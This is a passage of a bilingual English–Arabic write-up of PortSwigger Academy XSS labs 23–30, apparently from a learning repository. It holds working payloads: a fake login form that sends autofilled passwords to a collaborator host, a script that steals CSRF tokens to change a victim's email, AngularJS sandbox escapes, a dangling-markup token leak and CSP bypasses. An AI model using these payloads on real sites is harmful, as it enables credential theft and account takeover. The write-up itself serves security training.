**إيه اللي بيحصل:** بنستغل stored XSS نحقن فورم login وهمي. الـ password manager أو المتصفح بيملي البيانات تلقائياً، وبعدين بنسرقها.

**الـ Payload:**
```html
<input name=username id=username>
<input type=password name=password onchange="
  if(this.value.length)
    fetch('https://BURP-COLLABORATOR-SUBDOMAIN',{
      method:'POST',
      mode:'no-cors',
      body:username.value+':'+this.value
    });
">
```

**ليه بتنجح؟** الـ password manager بتاع المتصفح بيملي الـ form fields المحقونة تلقائياً. لما حقل الـ password يتغير (الـ auto-fill بيشغل `onchange`)، البيانات بتتبعت لـ server بتاعنا.

---

<a name="lab-23"></a>
## Lab 23 — Exploiting XSS to bypass CSRF defenses
**Level:** 🔵 Practitioner | **Type:** XSS + CSRF Bypass

### 🇬🇧 English
**What's happening:** A stored XSS vulnerability lets us make authenticated requests on behalf of the victim. We use XSS to extract the CSRF token and change the victim's email.

**Payload:**
```html
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get','/my-account',true);
req.send();
function handleResponse() {
  var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
  var changeReq = new XMLHttpRequest();
  changeReq.open('post','/my-account/change-email',true);
  changeReq.send('csrf='+token+'&email=test@evil.com')
}
</script>
```

**Why it works:** XSS runs in the victim's browser context, bypassing same-origin policy. We first fetch their account page to grab the CSRF token, then use it to submit a legitimate-looking request.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** ثغرة stored XSS بتخلينا نعمل requests authenticated نيابةً عن الضحية. بنستخدم XSS نستخرج الـ CSRF token ونغير email الضحية.

**الـ Payload:**
```html
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get','/my-account',true);
req.send();
function handleResponse() {
  var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
  var changeReq = new XMLHttpRequest();
  changeReq.open('post','/my-account/change-email',true);
  changeReq.send('csrf='+token+'&email=test@evil.com')
}
</script>
```

**ليه بتنجح؟** XSS بتشتغل في context متصفح الضحية، وده بيتخطى الـ same-origin policy. بنـfetch صفحة الـ account بتاعتها الأول نجيب الـ CSRF token، وبعدين بنستخدمه نبعت request شكله قانوني.

---

<a name="lab-24"></a>
## Lab 24 — DOM XSS in `document.write` sink using source `location.search` inside a select element
**Level:** 🔵 Practitioner | **Type:** DOM XSS

### 🇬🇧 English
**What's happening:** A product page uses `document.write` to render a `<select>` element with stock locations. The location is read from `location.search`. We can inject outside the `<select>`.

**Payload (append to URL):**
```
&storeId=</select><img src=1 onerror=alert(1)>
```

**Why it works:** `document.write` outputs our input as raw HTML. By injecting `</select>` we close the select element, then inject a new tag with an event handler.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** صفحة منتج بتستخدم `document.write` ترندر `<select>` element بمواقع المخزون. الموقع بيتقرأ من `location.search`. ممكن نحقن خارج الـ `<select>`.

**الـ Payload (يتضاف للـ URL):**
```
&storeId=</select><img src=1 onerror=alert(1)>
```

**ليه بتنجح؟** `document.write` بتطلع الـ input بتاعنا كـ HTML خام. بحقن `</select>` بنقفل الـ select element، وبعدين بنحقن tag جديد بـ event handler.

---

<a name="lab-25"></a>
## Lab 25 — Reflected XSS with AngularJS sandbox escape without strings
**Level:** 🔴 Expert | **Type:** DOM XSS (AngularJS Sandbox Escape)

### 🇬🇧 English
**What's happening:** AngularJS sandbox prevents direct access to dangerous objects. We need to escape it without using any string literals (quotes are filtered).

**Payload:**
```
1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

**Why it works:** This exploits AngularJS's `orderBy` filter. By overwriting `charAt` and using `fromCharCode` to construct the string `x=alert(1)` without using quotes, we escape the sandbox and execute arbitrary code.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** AngularJS sandbox بيمنع الوصول المباشر للـ objects الخطيرة. محتاجين نخرج منه من غير ما نستخدم أي string literals (الـ quotes متفلترة).

**الـ Payload:**
```
1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

**ليه بتنجح؟** ده بيستغل `orderBy` filter بتاع AngularJS. بالكتابة على `charAt` واستخدام `fromCharCode` نبني الـ string `x=alert(1)` من غير quotes، بنخرج من الـ sandbox وننفذ كود اعتباطي.

---

<a name="lab-26"></a>
## Lab 26 — Reflected XSS with AngularJS sandbox escape and CSP
**Level:** 🔴 Expert | **Type:** DOM XSS (AngularJS + CSP)

### 🇬🇧 English
**What's happening:** Both AngularJS sandbox AND CSP (Content Security Policy) are active. CSP blocks inline scripts and external sources. We must use only what CSP allows.

**Payload:**
```
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>
```
Triggered via URL fragment: `#x` to auto-focus the input.

**Why it works:** CSP allows AngularJS directives since they're in the allowed script source. `ng-focus` fires when the element is focused. `$event.composedPath()` returns an array, and `orderBy` evaluates the expression, escaping the sandbox via a different code path that CSP can't block.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** AngularJS sandbox وCSP (Content Security Policy) الاتنين شغالين. CSP بيحجب inline scripts والمصادر الخارجية. لازم نستخدم بس اللي CSP بيسمح بيه.

**الـ Payload:**
```
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>
```
يتشغل عن طريق URL fragment: `#x` يعمل auto-focus للـ input.

**ليه بتنجح؟** CSP بيسمح بـ AngularJS directives لأنها في الـ allowed script source. `ng-focus` بيشتغل لما العنصر يتـfocus. `$event.composedPath()` بيرجع array، و`orderBy` بيقيّم الـ expression، بيهرب من الـ sandbox عن طريق code path مختلف CSP ماعرفش يحجبه.

---

<a name="lab-27"></a>
## Lab 27 — Reflected XSS with event handlers and `href` attributes blocked
**Level:** 🔴 Expert | **Type:** Reflected XSS

### 🇬🇧 English
**What's happening:** All event handlers and `href` attributes are blocked. We need to execute JS without any event handlers.

**Payload:**
```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a></svg>
```

**Why it works:** SVG `<animate>` can change element attributes over time. By animating the `href` of an SVG `<a>` element to `javascript:alert(1)`, we effectively set a `javascript:` URI without directly writing `href=`. Clicking the text executes the payload.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** كل event handlers وattributes `href` محجوبة. محتاجين ننفذ JS من غير أي event handlers.

**الـ Payload:**
```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a></svg>
```

**ليه بتنجح؟** SVG `<animate>` ممكن يغير attributes للعناصر على مدار الوقت. بتحريك الـ `href` بتاع SVG `<a>` element لـ `javascript:alert(1)`، بنضبط بشكل فعلي `javascript:` URI من غير ما نكتب `href=` مباشرةً. الضغط على النص بينفذ الـ payload.

---

<a name="lab-28"></a>
## Lab 28 — Reflected XSS in a JavaScript URL with some characters blocked
**Level:** 🔴 Expert | **Type:** Reflected XSS

### 🇬🇧 English
**What's happening:** A link's `href` is constructed with user input in a JavaScript URL context. Some characters are blocked. We need to call `alert()` with the post ID using only allowed characters.

**Payload:**
```
https://LAB-ID.web-security-academy.net/post?postId=5&%27},x=x=%3E{throw/**/onerror=alert,1337},toString=x,window%2b%27%27,{x:%27
```

**Why it works:** We use an arrow function and `throw` with `onerror` to call `alert`. The `throw` statement passes a value to the `onerror` handler. Using `/**/` instead of spaces and URL-encoding blocked characters allows us to bypass the filter.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** الـ `href` بتاع لينك بيتبنى مع input المستخدم في JavaScript URL context. بعض الحروف محجوبة. محتاجين نستدعي `alert()` مع الـ post ID باستخدام الحروف المسموحة بس.

**الـ Payload:**
```
https://LAB-ID.web-security-academy.net/post?postId=5&%27},x=x=%3E{throw/**/onerror=alert,1337},toString=x,window%2b%27%27,{x:%27
```

**ليه بتنجح؟** بنستخدم arrow function و`throw` مع `onerror` نستدعي `alert`. الـ `throw` statement بيبعت قيمة لـ `onerror` handler. باستخدام `/**/` بدل المسافات وURL-encoding للحروف المحجوبة، بنتخطى الـ filter.

---

<a name="lab-29"></a>
## Lab 29 — Reflected XSS protected by very strict CSP, with dangling markup attack
**Level:** 🔵 Practitioner | **Type:** CSP Bypass (Dangling Markup)

### 🇬🇧 English
**What's happening:** A very strict CSP prevents script execution. But we can use a "dangling markup" injection to leak data — specifically the CSRF token — via an open `<img src=` tag that captures subsequent HTML as part of its URL.

**Payload (injected into email field):**
```html
"><img src='https://COLLABORATOR/?
```

**Why it works:** The unclosed `src` attribute "swallows" subsequent HTML (including the CSRF token) as part of the URL, sending it to our server when the browser tries to load the image. CSP blocks scripts but can't block image requests.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** CSP صارم جداً بيمنع تنفيذ السكريبت. بس ممكن نستخدم هجوم "dangling markup" نسرب بيانات — تحديداً الـ CSRF token — عن طريق `<img src=` مفتوح يالتقط HTML اللاحق كجزء من الـ URL.

**الـ Payload (محقون في حقل email):**
```html
"><img src='https://COLLABORATOR/?
```

**ليه بتنجح؟** الـ `src` attribute المفتوحة "بتبلع" HTML اللاحق (بما فيه الـ CSRF token) كجزء من الـ URL، وبتبعته لـ server بتاعنا لما المتصفح يحاول يحمل الصورة. CSP بيحجب السكريبتات بس ماعرفش يحجب image requests.

---

<a name="lab-30"></a>
## Lab 30 — Reflected XSS protected by CSP, with CSP bypass
**Level:** 🔴 Expert | **Type:** CSP Bypass

### 🇬🇧 English
**What's happening:** A CSP is present but contains a misconfiguration — it includes a `script-src` directive that allows injection via a report endpoint which reflects back user input.

**Steps:**
1. Identify that the CSP has a `report-uri` directive.
2. Inject a CSP policy override via the `Content-Security-Policy` header injection through the report endpoint.

**Payload (in URL):**
```
?search=<script>alert(1)</script>&token=;script-src-elem 'unsafe-inline'
```

**Why it works:** The `token` parameter gets injected into the CSP header value, appending `script-src-elem 'unsafe-inline'` which overrides the script source policy and allows our inline script to execute.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** في CSP موجود بس فيه misconfiguration — بيتضمن `script-src` directive بيسمح بحقن عن طريق report endpoint اللي بيعكس input المستخدم.

**الخطوات:**
1. اكتشف إن الـ CSP فيه `report-uri` directive.
2. احقن CSP policy override عن طريق `Content-Security-Policy` header injection من خلال الـ report endpoint.

**الـ Payload (في الـ URL):**
```
?search=<script>alert(1)</script>&token=;script-src-elem 'unsafe-inline'
```

**ليه بتنجح؟** الـ `token` parameter بيتحقن في قيمة الـ CSP header، وبيضيف `script-src-elem 'unsafe-inline'` اللي بيـoverride سياسة مصدر السكريبت وبيسمح لـ inline script بتاعنا تنفذ.

---

## 🔑 Key Takeaways | أهم الدروس المستفادة

| Concept | English | عربي |
|---------|---------|------|
| **Reflected XSS** | Input reflected in response immediately | الـ input بيتعكس في الـ response فوراً |
| **Stored XSS** | Payload saved in DB, affects all visitors | الـ payload محفوظة في الـ DB وبتأثر كل الزوار |
| **DOM XSS** | Vulnerability in client-side JS code | الثغرة في كود JS على جهة العميل |
| **Sink** | Dangerous function receiving attacker data | الدالة الخطيرة اللي بتاخد بيانات المهاجم |
| **Source** | Attacker-controllable input (URL, cookie...) | الـ input اللي المهاجم يتحكم فيه |
| **CSP** | Browser policy restricting resource loading | سياسة المتصفح بتقيّد تحميل الـ resources |
| **AngularJS Sandbox** | Angular's attempt to restrict template expressions | محاولة Angular تقييد template expressions |

---

## 🛠️ Tools Used | الأدوات المستخدمة

- [Burp Suite](https://portswigger.net/burp) — Proxy, Intruder, Collaborator
- [PortSwigger XSS Cheat Sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)
- Browser DevTools

---

## ⚠️ Disclaimer | تنبيه قانوني

**English:** This repository is for **educational purposes only**. All techniques demonstrated here were practiced in a legal, controlled lab environment (PortSwigger Web Security Academy). Never use these techniques on systems you don't own or have explicit permission to test.

**عربي:** هذا المستودع لأغراض **تعليمية فقط**. كل التقنيات الموضحة هنا تم تطبيقها في بيئة معمل قانونية ومتحكم فيها (PortSwigger Web Security Academy). لا تستخدم هذه التقنيات أبداً على أنظمة لا تملكها أو ليس لديك إذن صريح باختبارها.

---

*Made with ❤️ | Solved all 30 XSS labs on PortSwigger Web Security Academy*
